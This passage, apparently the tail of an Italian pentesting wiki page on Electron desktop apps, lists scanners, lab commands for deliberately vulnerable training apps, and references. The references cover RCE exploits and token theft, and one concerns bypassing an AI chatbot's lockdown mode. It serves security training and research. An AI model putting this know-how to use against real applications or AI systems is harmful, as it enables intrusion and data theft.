- [**Electrolint**](https://github.com/ksdmitrieva/electrolint) è un plugin open source per VS Code destinato alle applicazioni Electron che utilizza Electronegativity.
- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan) verifica la presenza di librerie di terze parti vulnerabili.
- [**Electro.ng**](https://electro.ng/) è uno strumento commerciale per l'analisi della sicurezza delle applicazioni Electron.

## <span class="translation-source-anchor" id="labs"></span>Laboratori

In [https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s) puoi trovare un laboratorio per sfruttare le vulnerabilità delle applicazioni Electron.<sup>[[4]](#references)</sup>

Questi comandi ti aiutano a svolgere il laboratorio:

```bash
# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

Indirizzo pubblicato in precedenza per i segnalibri esistenti: [Applicazioni desktop Electron](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation). Il percorso dell’intera pagina reindirizza qui; il frammento storico non è più mantenuto.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Phishing e raccolta di credenziali nelle applicazioni Electron](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Lettura arbitraria di file nell’app desktop Facebook Messenger](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron: sfruttare l’assenza di isolamento del contesto - CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [Workshop sull’hacking delle moderne app desktop mediante XSS e RCE](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking - una raccolta curata di risorse sulla (in)sicurezza di Electron.js](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Uso improprio delle API di Electron: la prima scelta di un attaccante](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [Payload RCE per nodeIntegration di Electron](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [RCE con un clic nelle applicazioni Electron](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [I pericoli di shell.openExternal() di Electron: molti percorsi verso l’esecuzione di codice da remoto](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [Consentire URL arbitrari significa aspettarsi l’esecuzione di codice arbitrario](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [Ottenere RCE in un noto strumento di chat giapponese tramite una funzionalità obsoleta di Electron](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord Desktop - Esecuzione di codice da remoto](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code - Esecuzione di codice da remoto in modalità con restrizioni (CVE-2021-43908)](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [Furto di token GitHub con un clic tramite l’iniezione di eventi della tastiera nelle webview di VS Code](https://blog.ammaraskar.com/github-token-stealing)
- [15] [Issue #319593 di VS Code: le webview possono attivare scorciatoie da tastiera arbitrarie nell’area di lavoro principale](https://github.com/microsoft/vscode/issues/319593)
- [16] [PR #319705 di VS Code: richiedere conferma prima di aprire i notebook e smettere di accettare il contesto installExtension fornito dal chiamante](https://github.com/microsoft/vscode/pull/319705)
- [17] [PR #319813 di VS Code: bloccare la ritrasmissione programmatica di eventi di pressione dei tasti e clic nelle webview dei notebook](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89 / estensioni locali dell’area di lavoro](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 - MarkDoom: come ho compromesso tutti i principali IDE in 2 settimane](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt: compromettere app desktop popolari scoprendo al contempo una nuova superficie di attacco in Electron](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Sicurezza di Electron](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [webPreferences di BrowserWindow di Electron](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA: decodificare qualsiasi cosa tramite reverse engineering](https://github.com/morluto/rea)
- [24] [Ricostruzione degli artefatti JavaScript con REA](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [Flussi di lavoro di REA per applicazioni JavaScript su più livelli](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research – Bypass della Lockdown Mode di ChatGPT](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
